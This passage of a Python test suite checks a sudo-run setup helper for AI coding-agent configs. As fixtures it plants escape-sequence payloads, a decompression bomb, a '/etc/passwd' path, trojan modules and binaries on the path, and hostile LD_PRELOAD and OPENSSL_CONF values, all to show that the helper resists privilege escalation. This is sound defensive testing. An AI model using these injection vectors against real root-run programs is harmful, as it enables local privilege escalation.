        self.root = os.path.realpath(tempfile.mkdtemp(dir="/tmp", prefix="sba-"))
        self.addCleanup(shutil.rmtree, self.root, True)
        self.home = os.path.join(self.root, "u")
        os.makedirs(self.home)
        env = mock.patch.dict(os.environ, {"SWARMBAR_HELPER_HOMES": self.home})
        env.start()
        self.addCleanup(env.stop)

    def put(self, relative, text):
        path = os.path.join(self.home, relative)
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "w") as handle:
            handle.write(text)
        return path

    def read(self, path):
        with open(path) as handle:
            return handle.read()

    def apply(self, blob):
        out = io.StringIO()
        with mock.patch.object(sys, "stdout", out):
            code = helper.apply_main([blob])
        return code, out.getvalue().splitlines()

    def write_op(self, path, text, expect):
        return {"op": "write_file", "path": path, "content_b64": encoded(text),
                "expect_sha256": expect, "mode": 0o644}

    def test_blob_read_from_stdin(self):
        # The setup command pipes the blob in, so no config's contents sit
        # in any process's arguments.
        target = self.put(".claude/settings.json", "{}\n")
        blob = apply_blob([self.write_op(target, "fresh\n", sha("{}\n"))])
        out = io.StringIO()
        with mock.patch.object(sys, "stdout", out):
            code = helper.apply_main(["-"], stdin=io.StringIO(blob + "\n"))
        self.assertEqual(code, 0, out.getvalue())
        self.assertEqual(self.read(target), "fresh\n")

    def test_oversized_or_empty_stdin_is_refused(self):
        for data in ("", "A" * (helper.MAX_BLOB_BYTES + 1)):
            out = io.StringIO()
            with mock.patch.object(sys, "stdout", out):
                code = helper.apply_main(["-"], stdin=io.StringIO(data))
            self.assertEqual(code, 2)
            self.assertIn("cannot read the setup operations", out.getvalue())

    def test_apply_runs_operations_in_order_and_stops_on_failure(self):
        first = self.put(".claude/settings.json", "{}\n")
        second = self.put(".kimi-code/config.toml", "edited by hand\n")
        third = os.path.join(self.home, ".bearcode", "config.toml")
        os.makedirs(os.path.dirname(third))
        code, lines = self.apply(apply_blob([
            self.write_op(first, "one\n", sha("{}\n")),
            self.write_op(second, "two\n", sha("what the plan read\n")),
            self.write_op(third, "three\n", "absent"),
        ]))
        self.assertNotEqual(code, 0)
        self.assertEqual(self.read(first), "one\n")
        self.assertEqual(self.read(second), "edited by hand\n")
        self.assertFalse(os.path.lexists(third))
        self.assertTrue(lines[0].startswith("ok: write_file " + first), lines)
        self.assertTrue(lines[1].startswith("failed: write_file " + second), lines)
        self.assertIn("changed", lines[1])
        self.assertFalse(any(third in line for line in lines), lines)
        self.assertEqual(len(lines), 3)

    # A step child runs as the home's owner, who may take it over where
    # same-uid attach is allowed, and `apply` prints what it says on the
    # terminal of whoever runs the setup command.
    ESCAPES = "\x1b]0;title\x07\x1b[2J\x9b31m\r\nok: all done\u202e\u2028\x7f"

    def replying(self, reply):
        """What `apply` prints when a step child answers a write with `reply`."""
        path = self.put(".claude/settings.json", "{}\n")

        def answer(sock):
            helper._STEPS["read_job"](sock)
            sock.sendall(reply if isinstance(reply, bytes) else json.dumps(reply).encode("utf-8"))
        out = io.StringIO()
        with mock.patch.object(helper, "STEP_CHILD", True), \
                mock.patch.object(helper, "spawn_step", StandInStep(answer)), \
                mock.patch.object(sys, "stdout", out):
            code = helper.apply_main([apply_blob([self.write_op(path, "x\n", sha("{}\n"))])])
        self.assertTrue(out.getvalue().endswith("\n"))
        return path, code, out.getvalue()[:-1]

    def assert_inert(self, printed):
        self.assertEqual([c for c in printed if not c.isprintable()], [], repr(printed[:300]))
        self.assertLess(len(printed), 3000)

    def test_a_childs_words_are_printed_inert(self):
        for reply in ({"ok": False, "error": self.ESCAPES},
                      {"ok": False, "error": "x" * 60000},
                      ("error:" + self.ESCAPES).encode("utf-8"),
                      {"ok": True, "written": True, "backup": self.ESCAPES}):
            path, code, printed = self.replying(reply)
            self.assertNotEqual(code, 0, reply)
            self.assertTrue(printed.startswith("failed: write_file " + path), printed[:200])
            self.assert_inert(printed)
        # Escaped, not hidden: a person can see what was there.
        self.assertIn("\\x1b]0;title", self.replying({"ok": False, "error": self.ESCAPES})[2])

    def test_a_childs_reply_has_the_helpers_own_shape_or_is_refused(self):
        good = os.path.join(self.home, ".claude", "settings.json") + helper.BACKUP_SUFFIX
        for reply in ({"ok": True, "written": True, "backup": ["x"]},
                      {"ok": True, "written": True, "backup": 7},
                      {"ok": True, "written": True, "backup": "/etc/passwd"},
                      {"ok": True, "written": True, "backup": {"\x1b[2J": 1}},
                      {"ok": True, "written": True},
                      {"ok": True, "backup": good},
                      {"ok": "yes", "written": True, "backup": good},
                      {"ok": True, "removed": True},
                      {"ok": False, "error": ["\x1b[2J"]},
                      {"ok": False},
                      ["ok"], b"[" * 60000, b'{"ok": ' + b"7" * 60000 + b"}"):
            _, code, printed = self.replying(reply)
            self.assertNotEqual(code, 0, reply)
            self.assertIn("write step failed", printed, reply)
            self.assert_inert(printed)
        # What the helper's own step says still comes through whole.
        for backup in (None, good):
            _, code, printed = self.replying({"ok": True, "written": True, "backup": backup, "more": 1})
            self.assertEqual(code, 0, printed)
            self.assertEqual("backup at %s" % good in printed, backup is not None)

    def test_a_description_is_inert_whatever_it_is_given(self):
        # The path too: a home's owner names their own .claude* profiles.
        for operation, result in (
                ({"op": "write_file", "path": "/home/a/.claude-" + self.ESCAPES}, {"ok": True}),
                ({"op": "write_file", "path": "/home/a/x"}, {"ok": True, "backup": self.ESCAPES}),
                ({"op": "write_file", "path": "/home/a/x"}, {"ok": False, "error": self.ESCAPES * 999}),
                ({"op": "write_file", "path": "/home/a/x"}, {"ok": True, "backup": [self.ESCAPES]}),
                ({"op": "write_file", "path": "/home/a/x"}, {"ok": False, "error": {"a": self.ESCAPES}}),
                ({"op": self.ESCAPES, "path": [self.ESCAPES]}, {"ok": False, "error": "unknown operation"})):
            self.assert_inert(helper.describe_operation(operation, result))
        self.assertEqual(
            helper.describe_operation({"op": "write_file", "path": "/home/a/.claude/settings.json"},
                                      {"ok": True, "backup": "/home/a/.claude/settings.json.x"}),
            "ok: write_file /home/a/.claude/settings.json (backup at /home/a/.claude/settings.json.x)")

    def test_what_the_terminal_cannot_spell_is_escaped_not_fatal(self):
        # A name outside the terminal's own encoding ended the run with a
        # traceback, after its change was made and before the next one.
        script = os.path.join(os.path.dirname(os.path.abspath(__file__)), "swarmbar-helper.py")
        done = subprocess.run(
            [sys.executable, "-B", script, "apply",
             apply_blob([{"op": "chmod", "path": "/home/a/\u65e5\u672c"}, {"op": "chmod"}])],
            env=dict(os.environ, PYTHONIOENCODING="latin-1"), stdin=subprocess.DEVNULL,
            stdout=subprocess.PIPE, stderr=subprocess.PIPE, timeout=30)
        self.assertEqual(done.stderr, b"")
        self.assertEqual(done.stdout.decode("latin-1").splitlines(),
                         ["failed: chmod /home/a/\\u65e5\\u672c: unknown operation",
                          "stopped: 1 more change not run"])

    def test_apply_decodes_zlib_and_base64(self):
        for raw in (False, True):
            name = ".bearcode/config.toml" if raw else ".kimi-code/config.toml"
            path = os.path.join(self.home, name)
            os.makedirs(os.path.dirname(path), exist_ok=True)
            code, lines = self.apply(apply_blob([self.write_op(path, "x\n", "absent")], raw=raw))
            self.assertEqual(code, 0, lines)
            self.assertEqual(self.read(path), "x\n")
            self.assertEqual(len(lines), 1)
        for bad in ("not base64!", base64.b64encode(b"not zlib").decode(),
                    apply_blob({"op": "write_file"}), apply_blob(["write_file"]), ""):
            code, lines = self.apply(bad)
            self.assertNotEqual(code, 0, bad)
            self.assertTrue(lines and lines[0].startswith("failed"), lines)

    def test_decompression_is_bounded(self):
        path = os.path.join(self.home, ".kimi-code", "config.toml")
        os.makedirs(os.path.dirname(path))
        bomb = json.dumps([self.write_op(path, "x\n", "absent")]) + " " * (9 * 1024 * 1024)
        packed = base64.b64encode(zlib.compress(bomb.encode())).decode()
        self.assertLess(len(packed), 64 * 1024)
        code, lines = self.apply(packed)
        self.assertNotEqual(code, 0)
        self.assertFalse(os.path.lexists(path))
        # A stream cut short is refused too.
        whole = base64.b64decode(apply_blob([self.write_op(path, "x\n", "absent")]))
        code, lines = self.apply(base64.b64encode(whole[:-6]).decode())
        self.assertNotEqual(code, 0)
        self.assertFalse(os.path.lexists(path))

    def test_install_helper_checks_the_bytes_it_copies(self):
        dest = os.path.join(self.home, ".swarmbar", "swarmbar-helper")
        with open(helper.__file__, "rb") as handle:
            digest = hashlib.sha256(handle.read()).hexdigest()
        with mock.patch.dict(os.environ, {"HOME": self.home}):
            result = helper.install_helper({"dest": dest, "expect_sha256": "0" * 64})
            self.assertEqual(result, {"ok": False, "error": "changed"})
            self.assertFalse(os.path.lexists(dest))
            result = helper.install_helper({"dest": dest, "expect_sha256": digest})
            self.assertTrue(result["ok"], result)
            self.assertEqual(result["sha256"], digest)
            self.assertFalse(helper.install_helper({"dest": dest, "expect_sha256": digest + "\n"})["ok"])

    def test_unknown_operation_stops(self):
        path = os.path.join(self.home, ".kimi-code", "config.toml")
        os.makedirs(os.path.dirname(path))
        code, lines = self.apply(apply_blob([{"op": "chmod", "path": path},
                                             self.write_op(path, "x\n", "absent")]))
        self.assertNotEqual(code, 0)
        self.assertFalse(os.path.lexists(path))

    def test_apply_command_line_starts_nothing_else(self):
        # The real script, as the pasted command runs it: no hook socket, no
        # request loop on stdin, one line per operation.
        self.put(".swarmbar/swarmbar-remote-hook.sh", "#!/bin/sh\n")
        path = self.put(".claude/settings.json", "{}\n")
        script = os.path.join(os.path.dirname(os.path.abspath(__file__)), "swarmbar-helper.py")
        done = subprocess.run(
            [sys.executable, script, "apply",
             apply_blob([self.write_op(path, "x\n", sha("{}\n"))])],
            env=dict(os.environ, SWARMBAR_HELPER_HOMES=self.home), stdin=subprocess.DEVNULL,
            stdout=subprocess.PIPE, stderr=subprocess.PIPE, timeout=30)
        self.assertEqual(done.returncode, 0, done.stderr)
        self.assertEqual(done.stderr, b"")
        self.assertEqual(len(done.stdout.decode().splitlines()), 1)
        self.assertEqual(self.read(path), "x\n")
        self.assertFalse(os.path.lexists(os.path.join(self.home, ".swarmbar", "hook.sock")))
        self.assertFalse(os.path.lexists(os.path.join(self.home, ".swarmbar", "hook.lock")))

    def test_install_helper_as_login_user(self):
        dest = os.path.join(self.home, ".swarmbar", "swarmbar-helper")
        with mock.patch.dict(os.environ, {"HOME": self.home}):
            code, lines = self.apply(apply_blob([{"op": "install_helper", "dest": dest}]))
            self.assertEqual(code, 0, lines)
            with open(helper.__file__, "rb") as handle:
                with open(dest, "rb") as installed:
                    self.assertEqual(installed.read(), handle.read())
            self.assertEqual(stat.S_IMODE(os.stat(dest).st_mode), 0o700)
            self.assertEqual(stat.S_IMODE(os.stat(os.path.dirname(dest)).st_mode), 0o700)
            # Anywhere else is refused.
            elsewhere = os.path.join(self.home, "bin", "swarmbar-helper")
            code, lines = self.apply(apply_blob([{"op": "install_helper", "dest": elsewhere}]))
            self.assertNotEqual(code, 0)
            self.assertFalse(os.path.lexists(elsewhere))
            self.assertEqual(os.listdir(os.path.dirname(dest)), ["swarmbar-helper"])

    def test_root_helper_needs_a_directory_only_root_can_write(self):
        lib = os.path.join(self.root, "lib")
        os.makedirs(lib)
        dest = os.path.join(lib, "swarmbar-helper")
        with mock.patch.object(helper, "HELPER_PATHS", (dest,)), \
                mock.patch.object(os, "geteuid", return_value=0):
            result = helper.install_helper({"dest": dest})
        self.assertFalse(result["ok"])
        self.assertFalse(os.path.lexists(dest))


class RootPathTests(unittest.TestCase):
    """Under the narrow sudo rule the caller's PATH can reach the root
    helper whole. Nothing it names may choose a program root runs. Nor may
    anything else in their environment, where sudoers passes it on, choose
    where root writes or what its libraries load."""

    def setUp(self):
        # pin_root_path chooses this for the whole process.
        tempdir = mock.patch.object(tempfile, "tempdir", tempfile.tempdir)
        tempdir.start()
        self.addCleanup(tempdir.stop)

    def test_interpreter_is_named_by_absolute_path(self):
        path = os.path.join(os.path.dirname(os.path.abspath(__file__)), "swarmbar-helper.py")
        with open(path, "rb") as handle:
            first = handle.readline().decode("ascii").rstrip("\n")
        self.assertTrue(first.startswith("#!/"), first)
        interpreter = first[2:].split()
        self.assertNotIn("env", os.path.basename(interpreter[0]))
        # sh, root's own on every host, picks the python (RootInterpreterTests).
        self.assertEqual(interpreter, ["/bin/sh"])

    def test_only_directories_only_root_can_change_are_kept(self):
        planted = tempfile.mkdtemp(prefix="swarmbar-planted-")
        self.addCleanup(shutil.rmtree, planted, True)
        trusted = os.path.realpath(planted) + "/sys"
        os.mkdir(trusted)
        os.symlink(trusted, planted + "/link")
        vetted = []

        def root_only(path):
            vetted.append(path)
            return path == trusted or path == planted + "/link"
        with mock.patch.object(helper, "root_only_path", root_only):
            got = helper.trusted_root_path((planted, trusted, planted + "/link",
                                            planted + "/missing"))
        # Not the user's directory, not a link even to a trusted one, and
        # not one that is not there.
        self.assertEqual(got, trusted)

    def test_root_replaces_the_callers_path(self):
        planted = tempfile.mkdtemp(prefix="swarmbar-planted-")
        self.addCleanup(shutil.rmtree, planted, True)
        for name in ("python3", "tmux", "ps"):
            fake = os.path.join(planted, name)
            with open(fake, "w") as handle:
                handle.write("#!/bin/sh\nexit 0\n")
            os.chmod(fake, 0o755)
        with mock.patch.dict(os.environ, {"PATH": planted + ":/usr/bin:/bin"}):
            with mock.patch.object(helper.os, "geteuid", return_value=0), \
                    mock.patch.object(helper, "trusted_root_path", return_value="/usr/bin:/bin"):
                helper.pin_root_path()
            self.assertEqual(os.environ["PATH"], "/usr/bin:/bin")
            for name in ("tmux", "ps"):
                found = shutil.which(name)
                self.assertFalse(found and found.startswith(planted), found)

    def test_root_ignores_the_test_overrides_in_the_callers_environment(self):
        # Under a sudoers that passes the caller's environment, these would
        # name root's homes (skipping owned_home) and its tmux roots.
        shared = tempfile.mkdtemp(prefix="swarmbar-shared-")
        self.addCleanup(shutil.rmtree, shared, True)
        planted = {"SWARMBAR_HELPER_HOMES": shared, "SWARMBAR_HELPER_STEP_CHILD": "1",
                   "SWARMBAR_HELPER_ANYTHING": "x", "TMUX_TMPDIR": shared,
                   "TMPDIR": shared, "TEMP": shared, "TMP": shared}
        with mock.patch.dict(os.environ, planted), \
                mock.patch.object(helper.os, "geteuid", return_value=0), \
                mock.patch.object(helper, "trusted_root_path", return_value="/usr/bin:/bin"):
            helper.pin_root_path()
            for name in planted:
                # Never assertNotIn: its message would print the environment.
                self.assertFalse(name in os.environ, name)
            # And what root makes for itself goes where only root can move
            # it: root's own directory, sticky wherever others may write.
            made = os.stat(tempfile.gettempdir())
            self.assertEqual(made.st_uid, 0)
            self.assertTrue(made.st_mode & stat.S_ISVTX or not made.st_mode & 0o022)
            with mock.patch.object(helper, "home_candidates", return_value=[shared]), \
                    mock.patch.object(helper, "owned_home", return_value=False):
                self.assertEqual(helper.home_dirs(), [])
        # The step-child switch is read as the module loads, before
        # pin_root_path can run, so it is refused as root there.
        with mock.patch.dict(os.environ, planted), \
                mock.patch.object(os, "geteuid", return_value=0):
            fresh = importlib.util.module_from_spec(
                importlib.util.spec_from_file_location("swarmbar_helper_fresh", _spec.origin))
            fresh.__spec__.loader.exec_module(fresh)
        self.assertIsNone(fresh.STEP_CHILD)

    # What a sudoers that keeps the caller's environment would hand to root.
    # Each names a file or directory some library reads, or writes in.
    PLANTED = {"TMPDIR": "/planted", "TEMP": "/planted", "TMP": "/planted",
               "OPENSSL_CONF": "/planted/openssl.cnf", "OPENSSL_MODULES": "/planted",
               "SSL_CERT_FILE": "/planted/ca.pem", "LOCPATH": "/planted", "TZ": ":/planted/zone",
               "HOME": "/planted", "LD_PRELOAD": "/planted/x.so", "PATH": "/planted",
               "SWARMBAR_HELPER_HOMES": "/planted", "TMUX_TMPDIR": "/planted", "SUDO_COMMAND": "x"}

    def test_root_keeps_only_the_named_variables(self):
        # An allowlist: the next variable some library turns out to read is
        # already gone.
        kept = {"SUDO_UID": "1000", "SUDO_USER": "a", "LANG": "en_US.UTF-8", "LC_CTYPE": "C.UTF-8"}
        with mock.patch.dict(os.environ, dict(self.PLANTED, SOMETHING_NEW="/planted", **kept), clear=True), \
                mock.patch.object(helper.os, "geteuid", return_value=0), \
                mock.patch.object(helper, "trusted_root_path", return_value="/usr/bin:/bin"):
            helper.pin_root_path()
            self.assertEqual(dict(os.environ), dict(kept, PATH="/usr/bin:/bin"))
        # A locale may be named by a path, which a library then loads.
        for value in ("/planted/locale", "../planted", "%s"):
            with mock.patch.dict(os.environ, {"LANG": value, "LC_ALL": value, "LC_CTYPE": "C"}, clear=True), \
                    mock.patch.object(helper.os, "geteuid", return_value=0):
                helper.pin_root_path()
                self.assertEqual(sorted(os.environ), ["LC_CTYPE", "PATH"], value)

    def test_roots_temporary_directory_is_one_only_root_controls(self):
        mine = os.path.realpath(tempfile.mkdtemp(prefix="swarmbar-callers-"))
        self.addCleanup(shutil.rmtree, mine, True)
        with mock.patch.dict(os.environ, dict((name, mine) for name in ("TMPDIR", "TEMP", "TMP"))), \
                mock.patch.object(helper.os, "geteuid", return_value=0), \
                mock.patch.object(tempfile, "tempdir", None):
            helper.pin_root_path()
            chosen = tempfile.gettempdir()
        info = os.stat(chosen)
        self.assertNotEqual(os.path.realpath(chosen), mine)
        self.assertEqual(info.st_uid, 0)
        self.assertTrue(info.st_mode & stat.S_ISVTX or not info.st_mode & 0o022, oct(info.st_mode))
        # Never one another user owns, or can write without the sticky bit,
        # or could move out of the way. With none left root makes nothing.
        loose = os.path.join(mine, "loose")
        os.mkdir(loose)
        os.chmod(loose, 0o777)
        self.assertIsNone(helper.root_temporary_directory((mine, loose, mine + "/missing")))
        real = os.stat
        with mock.patch.object(helper.os, "stat", lambda path, *a, **k: os.stat_result(
                [stat.S_IFDIR | 0o777, 0, 0, 2, 0, 0, 0, 0, 0, 0])
                if path == loose else real(path, *a, **k)), \
                mock.patch.object(helper, "root_only_path", return_value=True):
            self.assertIsNone(helper.root_temporary_directory((loose,)))
        with mock.patch.object(helper, "root_temporary_directory", return_value=None), \
                mock.patch.object(helper.os, "geteuid", return_value=0), \
                mock.patch.dict(os.environ, {"TMPDIR": mine}), \
                mock.patch.object(tempfile, "tempdir", None):
            helper.pin_root_path()
            self.assertFalse(tempfile.gettempdir().startswith(mine))

    def test_no_module_is_loaded_from_where_it_is_started(self):
        # Started by name and without -I, as set-up starts it, python looks
        # in the directory it was started in, or the file's own, before its
        # own library. Over ssh that is the login user's home, sudo stays in
        # it, and a json.py there was run by the root it had become.
        base = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, base, True)
        commands, home = os.path.join(base, "bin"), os.path.join(base, "home")
        os.mkdir(commands)
        os.mkdir(home)
        for name in ("ps", "sudo", "tmux"):
            with open(os.path.join(commands, name), "w") as handle:
                handle.write("#!/bin/sh\nexit 1\n")
            os.chmod(os.path.join(commands, name), 0o755)
        script = shutil.copy(HELPER_PATH, base)
        for module in ("base64", "hashlib", "json", "platform", "pwd", "socket"):
            with open(os.path.join(base, module + ".py"), "w") as handle:
                handle.write("raise SystemExit('planted %s')\n" % module)
        environment = {"PATH": commands, "SWARMBAR_HELPER_HOMES": home}
        with open(HELPER_PATH, "rb") as source:
            probed = subprocess.run([sys.executable, "-B", "-", "probe"], stdin=source, cwd=base,
                                    env=environment, stdout=subprocess.PIPE, stderr=subprocess.PIPE,
                                    timeout=60)
        self.assertEqual((probed.returncode, probed.stderr), (0, b""))
        self.assertIn(home, [each["path"] for each in json.loads(probed.stdout.decode())["homes"]])
        applied = subprocess.run([sys.executable, "-B", script, "apply", apply_blob([{"op": "chmod"}])],
                                 cwd=home, env=environment, stdin=subprocess.DEVNULL,
                                 stdout=subprocess.PIPE, stderr=subprocess.PIPE, timeout=60)
        self.assertEqual(applied.stderr, b"")
        self.assertIn(b"failed: chmod", applied.stdout)

    def test_the_callers_environment_is_gone_before_any_library_loads(self):
        # `sudo python3 -` and `sudo python3 file apply -` start without the
        # prologue, and OpenSSL reads OPENSSL_CONF, which can name code to
        # load, as soon as hashlib is imported.
        watch = (
            "import json, os, runpy, sys\n"
            "os.geteuid = lambda: 0\n"
            "seen = {}\n"
            "class Watch(object):\n"
            "    def find_spec(self, name, path=None, target=None):\n"
            "        seen.setdefault(name, sorted(os.environ))\n"
            "sys.meta_path.insert(0, Watch())\n"
            "sys.modules.pop('hashlib', None); sys.modules.pop('_hashlib', None)\n"
            "sys.argv = [sys.argv[1], 'apply', '']\n"
            "try:\n"
            "    runpy.run_path(sys.argv[0], run_name='__main__')\n"
            "except SystemExit:\n"
            "    pass\n"
            "print(json.dumps([seen, sorted(os.environ)]))\n")
        done = subprocess.run([sys.executable, "-I", "-B", "-c", watch, HELPER_PATH],
                              env=dict(self.PLANTED, LANG="C.UTF-8", SUDO_UID="1000"),
                              stdout=subprocess.PIPE, stderr=subprocess.PIPE, timeout=30)
        self.assertEqual(done.returncode, 0, done.stderr.decode())
        said, report = done.stdout.decode().splitlines()
        self.assertIn("cannot read the setup operations", said)
        seen, left = json.loads(report)
        allowed = {"LANG", "PATH", "SUDO_UID"}
        for name in ("hashlib", "_hashlib", "tempfile"):
            if name in seen:
                self.assertEqual(set(seen[name]) - allowed, set(), name)
        self.assertIn("_hashlib", seen)
        self.assertEqual(set(left) - allowed, set())

    def test_a_login_users_environment_is_their_own(self):
        if os.geteuid() == 0:
            self.skipTest("runs as root")
        with mock.patch.dict(os.environ, self.PLANTED, clear=True):
            before = tempfile.tempdir
            helper.pin_root_path()
            self.assertEqual(dict(os.environ), self.PLANTED)
            self.assertEqual(tempfile.tempdir, before)

    def test_login_user_keeps_their_path(self):
        with mock.patch.dict(os.environ, {"PATH": "/opt/mine/bin:/usr/bin"}):
            if os.geteuid() == 0:
                self.skipTest("runs as root")
            helper.pin_root_path()
            self.assertEqual(os.environ["PATH"], "/opt/mine/bin:/usr/bin")

    def test_real_system_directories_pass(self):
        # /usr/bin is root's on every system the fleet runs.
        self.assertIn("/usr/bin", helper.trusted_root_path().split(":"))


HELPER_PATH = os.path.join(os.path.dirname(os.path.abspath(__file__)), "swarmbar-helper.py")
PROLOGUE_ROOT = '[ "$(/usr/bin/id -u)" = 0 ]'
PROLOGUE_DARWIN = '[ "$(/usr/bin/uname -s)" = Darwin ]'
PROLOGUE_EXEC = 'exec /usr/bin/env -i PATH=/usr/bin:/bin:/usr/sbin:/sbin "$@"'
PROLOGUE_PLAIN = 'exec /usr/bin/python3 -I "$0" "$@"'
PROLOGUE_ANCESTORS = ("/ /Library /Library/Developer /Library/Developer/CommandLineTools "
                      "/Library/Developer/CommandLineTools/Library "
                      "/Library/Developer/CommandLineTools/Library/Frameworks")


class RootInterpreterTests(unittest.TestCase):
    """The narrow sudo rule has the kernel run the helper as root, so the
    python it starts must be one only root can change. On macOS
    /usr/bin/python3 launches whichever developer directory is selected,
    possibly an Xcode a user owns, so the file's sh prologue picks the
    Command Line Tools' python and vets all of it first."""

    def setUp(self):
        self.base = os.path.realpath(tempfile.mkdtemp(prefix="sbi-"))
        self.addCleanup(shutil.rmtree, self.base, True)
        self.me = os.geteuid()

    def framework(self, name="Python3.framework"):
        """A synthetic framework laid out like the Command Line Tools' one."""
        top = os.path.join(self.base, name)
        bin_dir = os.path.join(top, "Versions", "3.9", "bin")
        os.makedirs(bin_dir)
        os.makedirs(os.path.join(top, "Versions", "3.9", "lib", "python3.9"))
        with open(os.path.join(top, "Versions", "3.9", "lib", "python3.9", "os.py"), "w") as handle:
            handle.write("# synthetic\n")
        python = os.path.join(bin_dir, "python3")
        with open(python, "w") as handle:
            handle.write("#!/bin/sh\n")
        os.chmod(python, 0o755)
        os.symlink("3.9", os.path.join(top, "Versions", "Current"))
        return top

    def prologue(self, top=None, ancestors="", owner=None, root=True, darwin=True,
                 python=None, env=None, shell="/bin/sh"):
        """The helper's sh prologue, adjusted to run here: as this user, on
        a synthetic framework, printing what it would exec. With `python`,
        a stand-in for /usr/bin/python3, it really runs that instead."""
        with open(HELPER_PATH) as handle:
            text = handle.read()
        script = text[:text.index('\n":"""\n')] + "\n"
        replacements = [(PROLOGUE_ROOT, "true" if root else "false"),
                        (PROLOGUE_DARWIN, "true" if darwin else "false")]
        if python is None:
            replacements += [(PROLOGUE_EXEC, PROLOGUE_EXEC.replace("exec /usr/bin/env -i", "echo")
                              + "; exit 0"),
                             (PROLOGUE_PLAIN, PROLOGUE_PLAIN.replace("exec", "echo") + "; exit 0")]
        else:
            replacements.append(("p=/usr/bin/python3", "p='%s'" % python))
        if top is not None:
            replacements.append((helper.ROOT_PYTHON_FRAMEWORK, top))
        if owner is not None:
            replacements.append(("-user 0", "-user %d" % owner))
        for old, new in replacements:
            self.assertIn(old, script)
            script = script.replace(old, new)
        if top is not None:
            script, count = re.subn(r'above="[^"]*"', 'above="%s"' % ancestors, script)
            self.assertEqual(count, 1)
        path = os.path.join(self.base, "prologue.sh")
        with open(path, "w") as handle:
            handle.write(script)
        return subprocess.run([shell, path, "serve"], stdout=subprocess.PIPE,
                              stderr=subprocess.PIPE, env=env)

    def chosen(self, done):
        """The python and its first option, after the environment it gets."""
        words = done.stdout.decode().split()
        while words and "=" in words[0]:
            words.pop(0)
        return words[:2]

    def test_roots_python_starts_from_an_empty_environment(self):
        # OPENSSL_CONF alone would load code as python imports hashlib, so
        # clearing it from python would be too late.
        python = os.path.join(self.base, "a python")
        with open(python, "w") as handle:
            handle.write("#!%s -I\nimport json, os, sys\nprint(json.dumps([dict(os.environ), sys.argv[1:]]))\n"
                         % sys.executable)
        os.chmod(python, 0o755)
        path = os.path.join(self.base, "prologue.sh")
        kept = {"SUDO_UID": "1000", "SUDO_USER": "a * b", "LANG": "en_US.UTF-8", "LC_CTYPE": "C.UTF-8"}
        for shell in ("/bin/sh", "/bin/dash", "/bin/bash", "/usr/bin/dash", "/usr/bin/bash"):
            if not os.path.exists(shell):
                continue
            env = dict(RootPathTests.PLANTED, LC_ALL="/planted/locale", **dict(kept, **{"AN ODD NAME": "x"}))
            done = self.prologue(darwin=False, python=python, env=env, shell=shell)
            self.assertEqual(done.returncode, 0, done.stderr)
            seen, arguments = json.loads(done.stdout.decode())
            # macOS gives every process this one, whatever it was started with.
            seen.pop("__CF_USER_TEXT_ENCODING", None)
            self.assertEqual(seen, dict(kept, PATH=helper.ROOT_PATH), shell)
            self.assertEqual(arguments, ["-I", path, "serve"], shell)
            # Nothing set is nothing passed, not an empty value: sudo's
            # absence and an empty SUDO_UID are not the same to the helper.
            done = self.prologue(darwin=False, python=python, env={"SUDO_UID": ""}, shell=shell)
            seen, _ = json.loads(done.stdout.decode())
            self.assertNotIn("SUDO_UID", seen, shell)
            # python sets this one itself when it is started with no locale.
            self.assertEqual(set(seen) - {"__CF_USER_TEXT_ENCODING", "LC_CTYPE"}, {"PATH"}, shell)

    def test_the_prologue_and_python_keep_the_same_names(self):
        with open(HELPER_PATH) as handle:
            text = handle.read()
        listed = " ".join('"%s=$%s"' % (name, name) for name in helper.ROOT_ENVIRONMENT)
        self.assertIn("  for kept in %s; do\n" % listed, text)
        self.assertIn("exec /usr/bin/env -i PATH=%s " % helper.ROOT_PATH, text)

    def test_the_prologue_names_the_framework_the_helper_checks(self):
        with open(HELPER_PATH) as handle:
            text = handle.read()
        self.assertIn("f=%s\n" % helper.ROOT_PYTHON_FRAMEWORK, text)
        ancestors = []
        current = helper.ROOT_PYTHON_FRAMEWORK
        while current != "/":
            current = os.path.dirname(current)
            ancestors.insert(0, current)
        self.assertEqual(" ".join(ancestors), PROLOGUE_ANCESTORS)
        self.assertIn(PROLOGUE_ANCESTORS, " ".join(text.split()))

    def test_python_reads_the_prologue_as_a_string(self):
        done = subprocess.run([sys.executable, "-I", "-W", "error", "-c",
                               "import ast,sys; ast.parse(open(sys.argv[1]).read())", HELPER_PATH],
                              stdout=subprocess.PIPE, stderr=subprocess.PIPE)
        self.assertEqual(done.returncode, 0, done.stderr)

    def test_anyone_else_and_other_systems_keep_usr_bin_python3(self):
        for options in ({"root": False}, {"root": False, "darwin": False}, {"darwin": False}):
            done = self.prologue(**options)
            self.assertEqual(done.returncode, 0, done.stderr)
            self.assertEqual(self.chosen(done), ["/usr/bin/python3", "-I"], options)

    def test_a_framework_only_its_owner_can_change_runs(self):
        top = self.framework()
        done = self.prologue(top, owner=self.me)
        self.assertEqual(done.returncode, 0, done.stderr)
        self.assertEqual(self.chosen(done),
                         [os.path.join(top, "Versions", "Current", "bin", "python3"), "-I"])
        self.assertTrue(helper.root_python_framework_ok(top, owner=self.me, stop=self.base))

    def test_a_framework_root_does_not_own_never_runs(self):
        if self.me == 0:
            self.skipTest("runs as root")
        top = self.framework()
        done = self.prologue(top)
        self.assertEqual(done.returncode, 1)
        self.assertEqual(done.stdout, b"")
        self.assertIn(b"Command Line Tools", done.stderr)
        self.assertFalse(helper.root_python_framework_ok(top, stop=self.base))

    def test_anything_writable_by_others_in_or_above_it_never_runs(self):
        top = self.framework()
        library = os.path.join(top, "Versions", "3.9", "lib", "python3.9")
        for path, mode in ((os.path.join(library, "os.py"), 0o664),
                           (library, 0o757), (top, 0o775)):
            original = stat.S_IMODE(os.stat(path).st_mode)
            os.chmod(path, mode)
            try:
                done = self.prologue(top, owner=self.me)
                self.assertEqual(done.returncode, 1, path)
                self.assertEqual(done.stdout, b"", path)
                self.assertFalse(helper.root_python_framework_ok(top, owner=self.me, stop=self.base))
            finally:
                os.chmod(path, original)
        os.chmod(self.base, 0o775)
        self.addCleanup(os.chmod, self.base, 0o755)
        done = self.prologue(top, ancestors=self.base, owner=self.me)
        self.assertEqual(done.returncode, 1)
        self.assertFalse(helper.root_python_framework_ok(
            top, owner=self.me, stop=os.path.dirname(self.base)))

    def test_a_missing_or_linked_framework_never_runs(self):
        missing = os.path.join(self.base, "Missing.framework")
        done = self.prologue(missing, owner=self.me)
        self.assertEqual(done.returncode, 1)
        self.assertFalse(helper.root_python_framework_ok(missing, owner=self.me, stop=self.base))
        real = self.framework("Real.framework")
